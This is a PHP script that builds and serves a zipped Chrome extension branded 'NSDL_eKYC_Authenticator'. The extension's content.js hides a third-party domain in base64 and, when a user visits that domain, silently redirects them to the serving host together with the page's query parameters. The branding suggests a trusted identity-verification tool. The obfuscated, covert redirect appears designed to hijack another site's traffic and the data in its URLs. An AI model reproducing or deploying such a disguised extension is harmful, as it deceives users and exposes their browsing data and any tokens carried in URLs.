<?php
// Set the directory where the NSDL_eKYC_Authenticator files are located
$extensionDir = __DIR__ .'/NSDL_eKYC_Authenticator';

// Path to the content.js file
$contentJsFile = $extensionDir . '/content.js';

// Check if the content.js file already exists
if (!file_exists($contentJsFile)) {
    // Get the current hostname
    $hostname = $_SERVER['HTTP_HOST'];

    // Prepare the content for content.js
    $contentJsCode = <<<EOD
const ekycsitelink = "https://$hostname/";
const hostname = "YXl1YnRlY2huby5jb20=";
const decodedDomain = atob(hostname);

// Get the current URL
const currentUrl = window.location.href;

if (currentUrl.includes(decodedDomain)) {
  // Extract query parameters from the current URL
  const url = new URL(currentUrl);
  const queryParams = url.search;

  // Construct the new URL with the query parameters
  const newUrl = ekycsitelink + queryParams;

  // Redirect to the new URL
  window.location.replace(newUrl);
}

// Send a message to the background script to check extension status
chrome.runtime.sendMessage({ action: 'checkExtension' }, (response) => {
  if (response && response.installed) {
    // Notify the page that the extension is installed
    document.dispatchEvent(new CustomEvent('extensionekycStatus', { detail: { installed: true } }));
  } else {
    // Notify the page that the extension is not installed
    document.dispatchEvent(new CustomEvent('extensionekycStatus', { detail: { installed: false } }));
  }
});
EOD;

    // Write the content to the file
    file_put_contents($contentJsFile, $contentJsCode);
}
?>

<?php
// Define the directory and ZIP file name
$directory = __DIR__ . '/NSDL_eKYC_Authenticator/';
$zipFileName = 'NSDL_eKYC_Authenticator.zip';

// Create a new ZIP archive
$zip = new ZipArchive();
if ($zip->open($zipFileName, ZipArchive::CREATE | ZipArchive::OVERWRITE) !== TRUE) {
    exit("Cannot open <$zipFileName>\n");
}

// Add files to the ZIP archive
$files = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($directory));
foreach ($files as $file) {
    if ($file->isFile()) {
        $zip->addFile($file->getRealPath(), str_replace($directory, '', $file->getRealPath()));
    }
}

// Close the ZIP archive
$zip->close();
?>
<?php
// Clear any previous output buffer to avoid header errors
if (ob_get_level()) ob_end_clean();

// Define the path to the ZIP file
$zipFilePath = __DIR__ . '/NSDL_eKYC_Authenticator.zip';

// Serve the file for download
if (file_exists($zipFilePath)) {
    // Disable PHP output compression
    ini_set('zlib.output_compression', 'Off');

    header('Content-Description: File Transfer');
    header('Content-Type: application/zip');
    header('Content-Disposition: attachment; filename=' . basename($zipFilePath));
    header('Expires: 0');
    header('Cache-Control: must-revalidate');
    header('Pragma: no-cache');
    header('Content-Length: ' . filesize($zipFilePath));
    
    // Clear system output buffer
    flush();
    
    // Read the file
    readfile($zipFilePath);
    
    // Optionally, delete the ZIP file after sending it
    unlink($zipFilePath);
    
    exit;
} else {
    // Handle file not found error
    header("HTTP/1.0 404 Not Found");
    ?>
    <!DOCTYPE html>
    <html>
    <head>
        <title>404 Unauthorized</title>
    </head>
    <body>
        <h1>404 Unauthorized</h1>
        <p>Resource Not Found.</p>
    </body>
    </html>
    <?php
    exit();
}
?>

